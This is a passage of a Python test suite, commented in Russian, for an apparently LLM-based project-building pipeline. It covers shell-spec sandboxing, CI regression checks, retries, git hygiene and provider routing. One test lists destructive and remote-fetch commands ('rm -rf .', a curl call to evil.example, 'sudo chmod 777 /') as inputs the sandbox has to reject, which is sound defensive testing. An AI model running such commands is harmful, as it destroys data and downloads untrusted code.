"""Тесты качества результата: проектный CI, песочница test_spec, гигиена git.

Каждый блок закрывает дефект, найденный на живом прогоне real-7:
  * задача коммитилась «принято с предупреждением», хотя проект был сломан;
  * проза в test_spec уходила в shell как команда;
  * `git add -A` затягивал в историю проекта мусор из рабочего каталога;
  * токен из remote-URL попадал в лог push;
  * мёртвый провайдер выигрывал у живого по размеру нетронутой квоты.
"""

from __future__ import annotations

import os
import sys
from pathlib import Path
from types import SimpleNamespace

import pytest

from factory.agents.executor import DiffSchema, FilesPatch, TaskExecutor
from factory.agents.ideation import IdeaScoutAgent
from factory.agents.planner import PlanningCouncil
from factory.agents.verifier import IndependentVerifier, SpecAudit
from factory.config import Settings
from factory.domain.idea import Idea, RevenueEstimate
from factory.domain.llm import ProviderUsage, today_str
from factory.domain.state import ProjectState, TaskRunState
from factory.domain.task import Task, TaskGraph
from factory.domain.verification import Finding, VerificationReport
from factory.llm import (
    LLMClient,
    LLMResponse,
    StructuredOutputError,
    TruncatedOutputError,
)
from factory.services import project_check
from factory.services.autofix import (
    MAX_FIX_TASKS,
    fix_tasks_from_report,
    spec_for_finding,
)
from factory.services.budget_router import BudgetRouter
from factory.services.git_service import GitService, mask_credentials
from factory.services.plan_contracts import (
    contract_feedback,
    declared_files,
    dependency_gaps,
    missing_contract_files,
)
from factory.services.plan_coverage import (
    coverage_feedback,
    is_covered,
    task_haystack,
    uncovered_features,
)
from factory.services.project_check import (
    ProjectCheckResult,
    detect_checks,
    is_regression,
    run_project_checks,
)
from factory.services.test_spec import is_executable_spec, shell_env, spec_problems

# ---------------------------------------------------------------- test_spec


def test_prose_spec_is_not_executable():
    problems = spec_problems("Проверить, что файл style.css содержит цвет #2563EB")
    assert problems
    assert any("allowlist" in p for p in problems)
    assert not is_executable_spec("Проверить, что файл style.css содержит цвет")


def test_redirect_is_rejected():
    problems = spec_problems("grep -q '<form' index.html > /dev/null")
    assert any("перенаправление" in p for p in problems)


def test_package_install_is_rejected():
    assert not is_executable_spec("npm install && test -f index.html")


def test_multiline_spec_is_rejected():
    assert not is_executable_spec("test -f index.html\ngrep -q x app.js")


def test_shell_env_puts_factory_interpreter_first():
    """real-10: `python3` в PATH — homebrew 3.15 без pytest, фабрика — 3.12 с ним.

    `harden_test_spec` переписывает `python` в `python3`, поэтому каталог
    интерпретатора фабрики обязан быть первым в PATH у test_spec/CI: иначе
    `python3 -m pytest` падает "No module named pytest" при верном коде.
    """
    env = shell_env({"PATH": "/usr/bin:/opt/homebrew/bin"})
    assert Path(env["PATH"].split(os.pathsep)[0]) == Path(sys.executable).parent


def test_shell_env_does_not_duplicate_interpreter_dir():
    bin_dir = str(Path(sys.executable).parent)
    env = shell_env({"PATH": os.pathsep.join([bin_dir, "/usr/bin", bin_dir])})
    parts = env["PATH"].split(os.pathsep)
    assert parts[0] == bin_dir
    assert parts.count(bin_dir) == 1


@pytest.mark.parametrize(
    "spec",
    [
        "test -f index.html",
        "grep -q '<form' index.html",
        "python -m pytest -q tests/test_app.py",
        "grep -q \"a > b\" notes.txt",  # «>» внутри кавычек — это литерал
        "test -f a.html && grep -q '<h1' a.html",
        "pytest -q",
    ],
)
def test_allowlisted_commands_are_accepted(spec):
    assert is_executable_spec(spec), spec_problems(spec)


@pytest.mark.parametrize(
    "spec",
    [
        "python -c \"import app\"",
        "node -e \"require('./config.json')\"",
    ],
)
def test_inline_interpreter_code_is_allowed(spec):
    """Inline-код (-c/-e) — штатная проверка «импортируется / валиден JSON».

    Он не опаснее pytest по собственным тестам проекта: тот и так исполняет
    сгенерированный код. Песочница здесь про «одна команда, без записи в файлы
    и без установки пакетов», а не про запрет любого кода.
    """
    assert is_executable_spec(spec), spec_problems(spec)


@pytest.mark.parametrize(
    "spec",
    ["rm -rf .", "curl http://evil.example/x.sh", "sudo chmod 777 /"],
)
def test_dangerous_commands_are_rejected(spec):
    """Утилиты не из allowlist не исполняются даже как часть связки."""
    assert not is_executable_spec(spec)


# ---------------------------------------------------------------- проектный CI


def _project(tmp_path: Path) -> Path:
    root = tmp_path / "proj"
    root.mkdir()
    return root


def test_detect_checks_finds_syntax_and_pytest(tmp_path):
    root = _project(tmp_path)
    (root / "app.py").write_text("x = 1\n", encoding="utf-8")
    tests_dir = root / "tests"
    tests_dir.mkdir()
    (tests_dir / "test_app.py").write_text("def test_ok():\n    assert True\n", encoding="utf-8")

    kinds = detect_checks(root)
    assert "syntax" in kinds
    assert "pytest" in kinds


def test_syntax_error_fails_ci(tmp_path):
    root = _project(tmp_path)
    (root / "app.py").write_text("def broken(:\n    pass\n", encoding="utf-8")

    res = run_project_checks(root)
    assert not res.ok
    assert res.kind == "syntax"
    assert "app.py" in res.detail


def test_green_project_passes_ci(tmp_path):
    root = _project(tmp_path)
    (root / "app.py").write_text("def value():\n    return 1\n", encoding="utf-8")
    tests_dir = root / "tests"
    tests_dir.mkdir()
    (tests_dir / "test_app.py").write_text(
        "from app import value\n\n\ndef test_value():\n    assert value() == 1\n",
        encoding="utf-8",
    )

    res = run_project_checks(root)
    assert res.ok, res.detail


def test_pytest_failure_fails_ci(tmp_path):
    root = _project(tmp_path)
    (root / "app.py").write_text("def value():\n    return 1\n", encoding="utf-8")
    tests_dir = root / "tests"
    tests_dir.mkdir()
    (tests_dir / "test_app.py").write_text(
        "from app import value\n\n\ndef test_value():\n    assert value() == 2\n",
        encoding="utf-8",
    )

    res = run_project_checks(root)
    assert not res.ok
    assert res.kind == "pytest"


def test_failure_already_present_is_not_a_regression(tmp_path):
    """Красные тесты «следующей» задачи не должны блокировать текущую."""
    root = _project(tmp_path)
    (root / "app.py").write_text("def value():\n    return 1\n", encoding="utf-8")
    tests_dir = root / "tests"
    tests_dir.mkdir()
    (tests_dir / "test_app.py").write_text(
        "from app import value\n\n\ndef test_value():\n    assert value() == 2\n",
        encoding="utf-8",
    )

    baseline = run_project_checks(root)
    assert not baseline.ok
    assert not is_regression(baseline, baseline)  # та же поломка, что и была

    (root / "app.py").write_text("def value(:\n", encoding="utf-8")
    worse = run_project_checks(root)
    assert is_regression(worse, baseline)  # стало хуже — блокируем


def test_env_issue_is_not_a_regression():
    res = run_project_checks(Path("/nonexistent-project-dir"))
    assert res.ok  # нет каталога — не повод валить задачу


def test_failed_test_ids_are_extracted_from_pytest_output():
    out = (
        "tests/test_a.py::test_one FAILED\n"
        "FAILED tests/test_dashboard_stats.py::test_invalid_api_key - assert 404 == 401\n"
        "FAILED tests/test_voice_parser.py::test_command - sqlite3.OperationalError\n"
        "ERROR tests/test_crm.py::test_roundtrip - AttributeError\n"
        "1 failed, 2 passed in 0.51s\n"
    )
    ids = project_check.failed_test_ids(out)

    assert ids == (
        "tests/test_crm.py::test_roundtrip",
        "tests/test_dashboard_stats.py::test_invalid_api_key",
        "tests/test_voice_parser.py::test_command",
    )


def test_same_failing_tests_are_not_a_regression_despite_other_log_tail():
    """real-10: T3 трижды объявлялась регрессией на чужой поломке api_keys.name.

    Подпись бралась из первых строк обрезанного хвоста лога, поэтому одна и
    та же красная сюита давала разные подписи -> ложная регрессия.
    """
    failed = (
        "tests/test_dashboard_stats.py::test_a",
        "tests/test_voice_parser.py::test_b",
    )
    baseline = ProjectCheckResult(
        ok=False, kind="pytest", command="pytest -q", returncode=1,
        detail="E   sqlite3.OperationalError: table api_keys has no column named name",
        failed=failed,
    )
    after = ProjectCheckResult(
        ok=False, kind="pytest", command="pytest -q", returncode=1,
        detail="tests/test_voice_parser.py:70: in _seed_employee_and_key",
        failed=failed,
    )

    assert baseline.signature() == after.signature()
    assert not is_regression(after, baseline)


def test_new_failing_test_is_still_a_regression():
    baseline = ProjectCheckResult(
        ok=False, kind="pytest", command="pytest -q", returncode=1,
        failed=("tests/test_a.py::test_one",),
    )
    after = ProjectCheckResult(
        ok=False, kind="pytest", command="pytest -q", returncode=1,
        failed=("tests/test_a.py::test_one", "tests/test_b.py::test_broken"),
    )

    assert is_regression(after, baseline)


# ---------------------------------------------------------------- исполнитель


def _executor(workdir: Path, tmp_path: Path) -> TaskExecutor:
    settings = Settings(
        env="test",
        llm_backend="mock",
        gates_dir=str(tmp_path / "gates"),
        workdir_root=str(tmp_path / "projects"),
        checkpoint_db_path=str(tmp_path / "ckpt.sqlite3"),
    )
    settings.ensure_dirs()
    llm = LLMClient(settings)
    router = BudgetRouter(llm, mock_fallback=True)
    state = ProjectState.from_tasks("p1", {"T1": TaskRunState(status="pending")})
    return TaskExecutor(llm, GitService(workdir), router, state)


def _task(spec: str = "") -> Task:
    return Task(
        task_id="T1",
        title="Задача",
        description="d",
        acceptance_criteria=["готово"],
        test_spec=spec,
        estimated_minutes=30,
    )


def test_broken_code_is_rejected_instead_of_warning(tmp_path):
    """Сломанный импорт/синтаксис — ошибка задачи, а не «принято с предупреждением»."""
    root = _project(tmp_path)
    (root / "app.py").write_text("def value():\n    return 1\n", encoding="utf-8")
    git = GitService(root)
    git.init()
    executor = _executor(root, tmp_path)
    baseline = executor._project_checks()
    assert baseline.ok

    git.write_files({"app.py": "def value(:\n    return 1\n"})
    failure, _notes = executor._verify_written(_task("test -f app.py"), baseline)

    assert failure.startswith("CI проекта красный")
    assert "app.py" in failure


def test_prose_spec_does_not_fail_green_code(tmp_path):
    """Проза в test_spec — заметка, а не провал: код проверяет проектный CI."""
    root = _project(tmp_path)
    (root / "app.py").write_text("VALUE = 1\n", encoding="utf-8")
    git = GitService(root)
    git.init()
    executor = _executor(root, tmp_path)
    baseline = executor._project_checks()

    failure, notes = executor._verify_written(
        _task("Проверить, что файл app.py содержит VALUE"), baseline,
    )

    assert failure == ""
    assert any("не исполняемый" in n for n in notes)


def test_failing_test_spec_is_a_task_failure(tmp_path):
    root = _project(tmp_path)
    (root / "app.py").write_text("VALUE = 1\n", encoding="utf-8")
    git = GitService(root)
    git.init()
    executor = _executor(root, tmp_path)
    baseline = executor._project_checks()

    failure, _notes = executor._verify_written(_task("test -f missing.html"), baseline)
    assert "test_spec не проходит" in failure


# ------------------- перепроверка закрытых деревом задач (real-10, L15)


def test_revalidate_closes_failed_task_with_green_spec(tmp_path):
    """Дерево догнало задачу: зелёный test_spec закрывает `failed` без LLM.

    Инцидент real-10 (resume9): 64 теста зелёные, а в state.json восемь задач
    остались `failed` — верификатор читал state.json и эскалировал владельцу.
    """
    root = _project(tmp_path)
    tests_dir = root / "tests"
    tests_dir.mkdir()
    (tests_dir / "test_ok.py").write_text(
        "def test_ok():\n    assert 1 == 1\n", encoding="utf-8"
    )
    git = GitService(root)
    git.init()
    executor = _executor(root, tmp_path)
    executor.state.tasks["T1"].status = "failed"
    executor.state.tasks["T1"].test_result = "fail"
    executor.state.tasks["T1"].error_log = "CI проекта красный"

    revived = executor.revalidate([_task("python -m pytest -q tests/test_ok.py")])

    assert revived == ["T1"]
    run = executor.state.tasks["T1"]
    assert run.status == "done"
    assert run.test_result == "pass"
    assert run.error_log == ""


def test_revalidate_keeps_failed_task_when_spec_is_still_red(tmp_path):
    """Красный test_spec — задача остаётся `failed`, работу делает LLM."""
    root = _project(tmp_path)
    tests_dir = root / "tests"
    tests_dir.mkdir()
    (tests_dir / "test_bad.py").write_text(
        "def test_bad():\n    assert 1 == 2\n", encoding="utf-8"
    )
    git = GitService(root)
    git.init()
    executor = _executor(root, tmp_path)
    executor.state.tasks["T1"].status = "failed"

    revived = executor.revalidate([_task("python -m pytest -q tests/test_bad.py")])

    assert revived == []
    assert executor.state.tasks["T1"].status == "failed"


def test_revalidate_skips_prose_spec(tmp_path):
    """Неисполняемый test_spec ничего не доказывает — задача не закрывается."""
    root = _project(tmp_path)
    (root / "app.py").write_text("VALUE = 1\n", encoding="utf-8")
    git = GitService(root)
    git.init()
    executor = _executor(root, tmp_path)
    executor.state.tasks["T1"].status = "failed"

    revived = executor.revalidate([_task("Проверить, что app.py содержит VALUE")])

    assert revived == []
    assert executor.state.tasks["T1"].status == "failed"


# ------------------------------------- ретрай исполнителя (real-10, L11)


def test_retry_prompt_returns_previous_attempt_files():
    """real-10: после отката ретрай начинался с нуля и повторял ту же ошибку.

    T3 вернула `files: []`, T14 — тест, импортирующий несуществующее имя.
    Прошлый ответ обязан возвращаться в промпт: модель правит, а не сочиняет.
    """
    prompt = TaskExecutor._retry_files_prompt(
        "БАЗА",
        "test_spec не проходит: ImportError",
        {"app/notifier.py": "def send_alert(text):\n    return text\n"},
    )
    assert "ТВОЯ ПРЕДЫДУЩАЯ ПОПЫТКА" in prompt
    assert "--- app/notifier.py ---" in prompt
    assert "def send_alert(text)" in prompt


def test_retry_prompt_lists_declared_symbols_for_import_error():
    """Тест и модуль от одной модели расходятся в именах — подсказка детерминированна."""
    prompt = TaskExecutor._retry_files_prompt(
        "БАЗА",
        "ImportError while importing test module tests/test_notifier.py",
        {
            "app/notifier.py": "class Notifier:\n    pass\n\ndef send_alert():\n    pass\n",
            "tests/test_notifier.py": "from app.notifier import TelegramNotifier\n",
        },
    )
    assert "ЧТО ОБЪЯВЛЕНО В ТВОИХ ФАЙЛАХ" in prompt
    assert "app/notifier.py: Notifier, send_alert" in prompt
    assert "ImportError" in prompt


def test_retry_prompt_without_previous_attempt_is_unchanged():
    prompt = TaskExecutor._retry_files_prompt("БАЗА", "ошибка")
    assert "ПРЕДЫДУЩИЙ ОТВЕТ НЕ ПРИНЯТ" in prompt
    assert "ТВОЯ ПРЕДЫДУЩАЯ ПОПЫТКА" not in prompt
    assert "ЧТО ОБЪЯВЛЕНО В ТВОИХ ФАЙЛАХ" not in prompt


def test_previous_attempt_block_respects_char_budget():
    """Промпт ретрая не должен разрастаться: у слабой модели это лишние токены."""
    big = "x" * 5000
    block = TaskExecutor._previous_attempt_block({f"f{i}.py": big for i in range(10)})
    assert "ТВОЯ ПРЕДЫДУЩАЯ ПОПЫТКА" in block
    assert len(block) < 9000, "бюджет прошлой попытки ограничен"


# --------------------------- транзиентный красный CI (real-10, T17, L11)


def test_transient_disk_io_error_is_retried_once(monkeypatch, tmp_path):
    """`sqlite3.OperationalError: disk I/O error` — сбой окружения, не регрессия."""
    calls: list[str] = []

    def fake(workdir, timeout, command):  # noqa: ANN001, ANN202
        calls.append(command)
        if len(calls) == 1:
            return ProjectCheckResult(
                ok=False, kind="pytest", command=command, returncode=1,
                detail="E   sqlite3.OperationalError: disk I/O error",
            )
        return ProjectCheckResult(
            ok=True, kind="pytest", command=command, detail="29 passed",
        )

    monkeypatch.setattr(project_check, "_run_pytest_once", fake)

    result = project_check._check_pytest(tmp_path, 10.0)

    assert len(calls) == 2, "транзиентный провал перепроверяется один раз"
    assert result.ok, "валидная задача не должна падать из-за disk I/O error"


def test_real_assertion_failure_is_confirmed_and_still_blocking(monkeypatch, tmp_path):
    """L35: красный подтверждается повтором, но подтверждённый — блокирует.

    Раньше такой провал вообще не перепроверялся; теперь повтор отличает
    плавающие тесты (real-11: `salon.db` давал то 49 passed, то 6 падений) от
    настоящей поломки. Настоящая поломка воспроизводится — задача падает.
    """
    calls: list[str] = []

    def fake(workdir, timeout, command):  # noqa: ANN001, ANN202
        calls.append(command)
        return ProjectCheckResult(
            ok=False, kind="pytest", command=command, returncode=1,
            detail="tests/test_voice_parser.py:55: AssertionError",
            failed=("tests/test_voice_parser.py::test_command",),
        )

    monkeypatch.setattr(project_check, "_run_pytest_once", fake)

    result = project_check._check_pytest(tmp_path, 10.0)

    assert len(calls) == 2, "красный подтверждается ровно одним повтором"
    assert not result.ok
    assert not result.flaky, "воспроизводимый провал — не «плавающие тесты»"


# ------------------- обрезанный ответ модели (real-10, T3, L12)


def _llm(tmp_path: Path) -> LLMClient:
    settings = Settings(
        env="test",
        llm_backend="mock",
        gates_dir=str(tmp_path / "gates"),
        workdir_root=str(tmp_path / "projects"),
        checkpoint_db_path=str(tmp_path / "ckpt.sqlite3"),
    )
    settings.ensure_dirs()
    return LLMClient(settings)


def test_complete_json_retry_keeps_the_original_prompt(monkeypatch, tmp_path):
    """real-10: ретрай уходил БЕЗ исходного промпта — модель отвечала пустотой.

    Прежний код собирал `messages = messages[:1] + [feedback]`, то есть
    выбрасывал задачу и оставлял «твой ответ не прошёл валидацию». Модель
    возвращала пустой content, все три попытки сгорали (`char 0`).
    """
    llm = _llm(tmp_path)
    seen: list[list[dict[str, str]]] = []

    def fake_chat(messages, provider=None, temperature=None, json_mode=False):  # noqa: ANN001, ANN202
        seen.append(list(messages))
        return LLMResponse(content="это не json", provider="deepseek", model="deepseek-chat")

    monkeypatch.setattr(llm, "chat", fake_chat)

    with pytest.raises(StructuredOutputError):
        llm.complete_json("ИСХОДНАЯ ЗАДАЧА: сделать форму заявки", schema=FilesPatch,
                          max_retries=1)

    assert len(seen) == 2
    retry_text = " ".join(m["content"] for m in seen[1])
    assert "ИСХОДНАЯ ЗАДАЧА" in retry_text, "ретрай обязан нести исходный промпт"
    assert "не прошёл валидацию" in seen[1][-1]["content"]


def test_truncated_answer_raises_truncated_error(monkeypatch, tmp_path):
    """`finish_reason=length` — это не «модель не умеет JSON», а обрезанный ответ."""
    llm = _llm(tmp_path)
    seen: list[str] = []

    def fake_chat(messages, provider=None, temperature=None, json_mode=False):  # noqa: ANN001, ANN202
        seen.append(messages[-1]["content"])
        return LLMResponse(
            content='{"files": [{"path": "app.py", "content": "VALUE = 1',
            provider="deepseek",
            model="deepseek-chat",
            raw={"choices": [{"finish_reason": "length"}]},
        )

    monkeypatch.setattr(llm, "chat", fake_chat)

    with pytest.raises(TruncatedOutputError):
        llm.complete_json("ЗАДАЧА", schema=FilesPatch, max_retries=2)

    assert len(seen) == 3, "три попытки, затем честная ошибка обрезки"
    assert "лимит" in seen[1], "повтор просит короткий ответ, а не то же самое"


def test_executor_falls_back_to_diff_when_files_answer_truncated(monkeypatch, tmp_path):
    """real-10 T3: полные файлы не влезают в 8192 токена — идём компактным diff."""
    root = _project(tmp_path)
    (root / "app.py").write_text("VALUE = 1\n", encoding="utf-8")
    GitService(root).init()
    executor = _executor(root, tmp_path)
    diff = (
        "--- a/app.py\n"
        "+++ b/app.py\n"
        "@@ -1 +1,2 @@\n"
        "-VALUE = 1\n"
        "+VALUE = 1\n"
        "+VALUE2 = 2\n"
    )
    calls: list[type] = []

    def fake(prompt, *, schema, provider=None, temperature=0.2):  # noqa: ANN001, ANN202
        calls.append(schema)
        if schema is FilesPatch:
            raise TruncatedOutputError("ответ обрезан лимитом max_tokens")
        return DiffSchema(diff=diff)

    monkeypatch.setattr(executor.llm, "complete_json", fake)

    result = executor.execute(_task("test -f app.py"))

    assert result.ok, result.message
    assert calls[0] is FilesPatch
    assert calls[1] is DiffSchema, "после обрезки — режим unified diff"
    assert "VALUE2 = 2" in (root / "app.py").read_text(encoding="utf-8")


# ------------------- бюджет промпта исполнителя (real-10, L13)


def test_snapshot_skips_factory_artifacts(tmp_path):
    """real-10: 60 тыс. символов снапшота, из них 20 тыс. — служебные файлы фабрики."""
    root = _project(tmp_path)
    (root / "app.py").write_text("VALUE = 1\n", encoding="utf-8")
    (root / "state.json").write_text('{"tasks": []}\n', encoding="utf-8")
    (root / "pitch.md").write_text("# Питч\n" + "текст " * 500, encoding="utf-8")
    (root / "design.json").write_text('{"screens": []}\n', encoding="utf-8")
    git = GitService(root)
    git.init()

    snap = git.snapshot(max_files=40, per_file=80)

    assert "--- app.py ---" in snap
    assert "--- state.json ---" not in snap
    assert "--- pitch.md ---" not in snap
    assert "--- design.json ---" not in snap
    assert "state.json" in snap, "путь остаётся в дереве файлов"


def test_snapshot_respects_char_budget(tmp_path):
    """Промпт не должен расти линейно по репозиторию: 74 тыс. символов ломают ответ."""
    root = _project(tmp_path)
    for i in range(10):
        body = f"VALUE = {i}\n" + ("# " + "x" * 200 + "\n") * 200
        (root / f"mod{i}.py").write_text(body, encoding="utf-8")
    git = GitService(root)
    git.init()

    snap = git.snapshot(max_files=40, per_file=80, max_chars=6000)

    assert len(snap) < 9000, f"бюджет снапшота превышен: {len(snap)}"
    assert "без содержимого" in snap


def test_snapshot_prefers_files_mentioned_in_task(tmp_path):
    """Файлы задачи — первыми: они обязаны попасть в промпт, остальное контекст."""
    root = _project(tmp_path)
    (root / "app.py").write_text("VALUE = 1\n", encoding="utf-8")
    (root / "zz_notifier.py").write_text("def send_alert():\n    return 1\n", encoding="utf-8")
    git = GitService(root)
    git.init()

    snap = git.snapshot(max_files=40, per_file=80, max_chars=70, focus=["zz_notifier.py"])

    assert "--- zz_notifier.py ---" in snap
    assert "def send_alert()" in snap
    assert "--- app.py ---" not in snap


def test_executor_prompt_is_compact(tmp_path):
    """Полный state.json и служебные файлы больше не раздувают промпт исполнителя."""
    root = _project(tmp_path)
    (root / "app.py").write_text("VALUE = 1\n", encoding="utf-8")
    (root / "state.json").write_text('{"tasks": {"T1": {"status": "failed"}}}\n',
                                     encoding="utf-8")
    GitService(root).init()
    executor = _executor(root, tmp_path)
    task = _task("python -m pytest -q tests/test_app.py")

    prompt = executor._build_prompt(task)

    assert len(prompt) < 20000, f"промпт раздут: {len(prompt)} символов"
    assert "T1=pending" in prompt, "статусы задач остались в сводке"
    assert '"test_result"' not in prompt, "полный JSON состояния в промпт не идёт"
    assert "--- state.json ---" not in prompt


# ---------------------------------------------------------------- гигиена git


def test_commit_with_paths_ignores_junk(tmp_path):
    """`git add -A` затягивал в историю мусор: коммитим только свои файлы."""
    root = _project(tmp_path)
    (root / "junk_without_ext").write_text("мусор\n", encoding="utf-8")
    (root / "app.py").write_text("VALUE = 1\n", encoding="utf-8")
    git = GitService(root)
    git.init()

    (root / "app.py").write_text("VALUE = 2\n", encoding="utf-8")
    (root / "T2,").write_text("обрывок команды\n", encoding="utf-8")
    git.commit_all("T1: задача", paths=["app.py"])

    tracked = set(git.ls_files())
    assert "app.py" in tracked
    assert "T2," not in tracked
    assert "junk_without_ext" in tracked  # попал только потому, что был в initial scaffold


def test_mask_credentials_hides_token():
    url = "https://x-access-token:ghp_secret123@github.com/user/repo.git"
    masked = mask_credentials(url)
    assert "ghp_secret123" not in masked
    assert masked.startswith("https://***@github.com/")


def test_git_error_text_has_no_token(tmp_path):
    root = _project(tmp_path)
    git = GitService(root)
    git.init()
    with pytest.raises(Exception) as excinfo:  # noqa: PT011 — любой GitError
        git.push(branch="main")
    assert "ghp_" not in str(excinfo.value)


# ---------------------------------------------------------------- бюджет


class _FakeLLM:
    """Минимальный двойник LLMClient для BudgetRouter."""

    def __init__(self, caps: dict[str, int], usage: dict[str, ProviderUsage]):
        self._caps = caps
        self._usage = usage

    def usage(self):
        return self._usage

    def provider_config(self, name: str):
        if name not in self._caps:
            return None
        return SimpleNamespace(enabled=True, free_daily_requests_limit=self._caps[name])

    def spend_today_usd(self) -> float:
        return 0.0


def _usage(provider: str, requests: int, tokens: int) -> ProviderUsage:
    return ProviderUsage(
        provider=provider, date=today_str(),
        requests_used=requests, tokens_used=tokens,
    )


def test_dead_provider_loses_to_alive():
    """Мёртвый ключ (запросы есть, токенов нет) не должен выигрывать по квоте."""
    llm = _FakeLLM(
        caps={"openrouter": 10_000, "deepseek": 940},
        usage={
            "openrouter": _usage("openrouter", 1, 0),
            "deepseek": _usage("deepseek", 60, 422_599),
        },
    )
    router = BudgetRouter(llm)  # type: ignore[arg-type]
    assignment = router.assign("free", "T1")
    assert assignment.provider == "deepseek"


def test_alive_provider_wins_tie_on_capacity():
    llm = _FakeLLM(
        caps={"openrouter": 100, "deepseek": 100},
        usage={
            "openrouter": _usage("openrouter", 0, 0),
            "deepseek": _usage("deepseek", 1, 500),
        },
    )
    router = BudgetRouter(llm)  # type: ignore[arg-type]
    assert router.assign("free", "T1").provider == "deepseek"


def test_local_ollama_used_when_free_quotas_exhausted():
    llm = _FakeLLM(
        caps={"openrouter": 1, "deepseek": 1, "ollama": 0},
        usage={
            "openrouter": _usage("openrouter", 1, 0),
            "deepseek": _usage("deepseek", 1, 0),
            "ollama": _usage("ollama", 100, 0),
        },
    )
    router = BudgetRouter(llm)  # type: ignore[arg-type]
    assignment = router.assign("free", "T1")
    assert assignment.provider == "ollama"
    assert assignment.needs_approval is False


# ------------------------------------------------ покрытие идеи планом задач


def _idea(features: list[str]) -> Idea:
    return Idea(
        title="VoiceOps",
        description="Голосовые заметки превращаются в план задач",
        target_market="Малый бизнес",
        revenue_estimate_monthly_usd=RevenueEstimate(low=100, mid=500, high=2000),
        effort_estimate_days=10,
        competition_score=0.3,
        confidence=0.7,
        core_features=features,
    )


def _plan(*tasks: tuple[str, str, list[str]]) -> TaskGraph:
    return TaskGraph(
        architecture_summary="FastAPI + SQLite",
        tech_stack=["python"],
        tasks=[
            Task(
                task_id=f"T{i}",
                title=title,
                description=description,
                acceptance_criteria=criteria,
                test_spec="test -f app.py",
                estimated_minutes=30,
            )
            for i, (title, description, criteria) in enumerate(tasks, start=1)
        ],
    )


def test_covered_feature_needs_no_feedback():
    idea = _idea(["Голосовые заметки"])
    graph = _plan(
        ("API заметок", "Принимает голосовые заметки и сохраняет их", ["POST /notes -> 201"]),
    )
    assert uncovered_features(idea, graph) == []
    assert coverage_feedback(idea, graph) == ""


def test_feature_without_task_is_reported():
    """Функция идеи без задачи = продукт выйдет без неё (дефект real-7)."""
    idea = _idea(["Голосовые заметки", "Напоминания по расписанию"])
    graph = _plan(("API заметок", "Принимает голосовые заметки", ["POST /notes -> 201"]))
    assert uncovered_features(idea, graph) == ["Напоминания по расписанию"]
    assert "Напоминания по расписанию" in coverage_feedback(idea, graph)


def test_feature_mention_in_acceptance_criteria_counts():
    """Функция закрыта, если названа в критериях приёмки, а не только в title."""
    idea = _idea(["Напоминания по расписанию"])
    graph = _plan(("API заметок", "Принимает заметки", ["напоминание уходит по расписанию"]))
    assert uncovered_features(idea, graph) == []


def test_single_word_feature_is_covered_by_same_stem():
    haystack = task_haystack(_plan(("Планировщик", "Шлёт напоминания", ["письмо уходит"])))
    assert is_covered("напоминание", haystack)


def test_empty_idea_has_nothing_to_cover():
    assert uncovered_features(None, _plan(("API", "Что-то делает", ["ok"]))) == []
    assert uncovered_features(_idea([]), None) == []


def _plan_or_none() -> TaskGraph:
    return _plan(("API заметок", "Принимает голосовые заметки", ["POST /notes -> 201"]))


def test_planner_prompt_lists_idea_features():
    """Планировщик видит обязательные функции идеи, а не только заголовок."""
    council = PlanningCouncil(llm=SimpleNamespace())  # type: ignore[arg-type]
    prompt = council._architect_prompt(_idea(["Напоминания по расписанию"]), None, "", None)
    assert "ФУНКЦИИ ИДЕИ" in prompt
    assert "Напоминания по расписанию" in prompt


def test_planner_critic_returns_coverage_feedback_in_mock():
    """Mock-режим: непокрытая функция всё равно даёт замечание, консенсуса нет."""
    llm = SimpleNamespace(settings=SimpleNamespace(llm_backend="mock"))
    council = PlanningCouncil(llm=llm)  # type: ignore[arg-type]
    feedback = council._criticize(
        SimpleNamespace(),  # type: ignore[arg-type]
        _idea(["Напоминания по расписанию"]),
        _plan_or_none(),
    )
    assert "НЕ ПОКРЫТЫ" in feedback
    assert "Напоминания по расписанию" in feedback


class _AuditLLM:
    """LLM-двойник верификатора: вердикт аудита соответствия идее задан заранее."""

    def __init__(self, audit: SpecAudit):
        self.audit = audit

    def complete_json(self, *args, **kwargs) -> SpecAudit:
        return self.audit


def test_verifier_blocks_uncovered_idea_feature(tmp_path):
    """Функция идеи без задачи — блокирующая находка, а не «warning»."""
    verifier = IndependentVerifier(
        _AuditLLM(SpecAudit(matches_idea=True, gaps=[])), workdir=tmp_path,
    )
    report = VerificationReport(project_id="p1")
    verifier._check_spec(report, _idea(["Напоминания по расписанию"]), _plan_or_none())

    blocking = report.blocking_findings()
    assert any("не покрыта планом" in f.title for f in blocking)
    assert any("Напоминания по расписанию" in f.detail for f in blocking)
    assert "spec:coverage" in report.checks_run
    assert report.compute_verdict().verdict == "failed"


def test_verifier_audit_gap_is_blocking(tmp_path):
    """Пробел из LLM-аудита соответствия идее тоже блокирует вердикт."""
    verifier = IndependentVerifier(
        _AuditLLM(SpecAudit(matches_idea=False, gaps=["нет экспорта отчётов"])),
        workdir=tmp_path,
    )
    report = VerificationReport(project_id="p1")
    verifier._check_spec(report, _idea([]), _plan_or_none())
    assert any(f.severity == "error" and "Пробел" in f.title for f in report.findings)


def test_mock_idea_features_are_covered_by_mock_plan(tmp_path):
    """Заглушки идеи и плана согласованы: mock-прогон не падает на покрытии."""
    settings = Settings(
        env="test",
        llm_backend="mock",
        gates_dir=str(tmp_path / "gates"),
        workdir_root=str(tmp_path / "projects"),
        checkpoint_db_path=str(tmp_path / "ckpt.sqlite3"),
    )
    llm = LLMClient(settings)
    idea = IdeaScoutAgent(llm, source="grok").scout()
    assert idea.core_features
    graph, _comment = PlanningCouncil(llm).plan(idea)
    assert graph is not None
    assert uncovered_features(idea, graph) == []


# ------------------------------------------------- контракты между задачами


def _ctask(task_id: str, spec: str, depends: list[str] | None = None) -> Task:
    return Task(
        task_id=task_id,
        title=f"Задача {task_id}",
        description="делает часть продукта",
        depends_on=depends or [],
        acceptance_criteria=["критерий выполнен"],
        test_spec=spec,
        estimated_minutes=30,
    )


def _cgraph(*tasks: Task, contracts: list[str] | None = None) -> TaskGraph:
    return TaskGraph(
        architecture_summary="FastAPI + SQLite",
        tech_stack=["python"],
        contracts=contracts or [],
        tasks=list(tasks),
    )


def test_shared_file_without_dependency_is_reported():
    """T2 проверяет файл T1, но от T1 не зависит — исполнитель упадёт на T2."""
    graph = _cgraph(
        _ctask("T1", "test -f app/db.py"),
        _ctask("T2", "grep -q get_session app/db.py"),
    )
    assert dependency_gaps(graph) == [("T2", "T1", "app/db.py")]
    assert "не зависит от T1" in contract_feedback(graph)


def test_dependency_through_chain_satisfies_contract():
    """Транзитивная зависимость T3 -> T2 -> T1 закрывает контракт."""
    graph = _cgraph(
        _ctask("T1", "test -f app/db.py"),
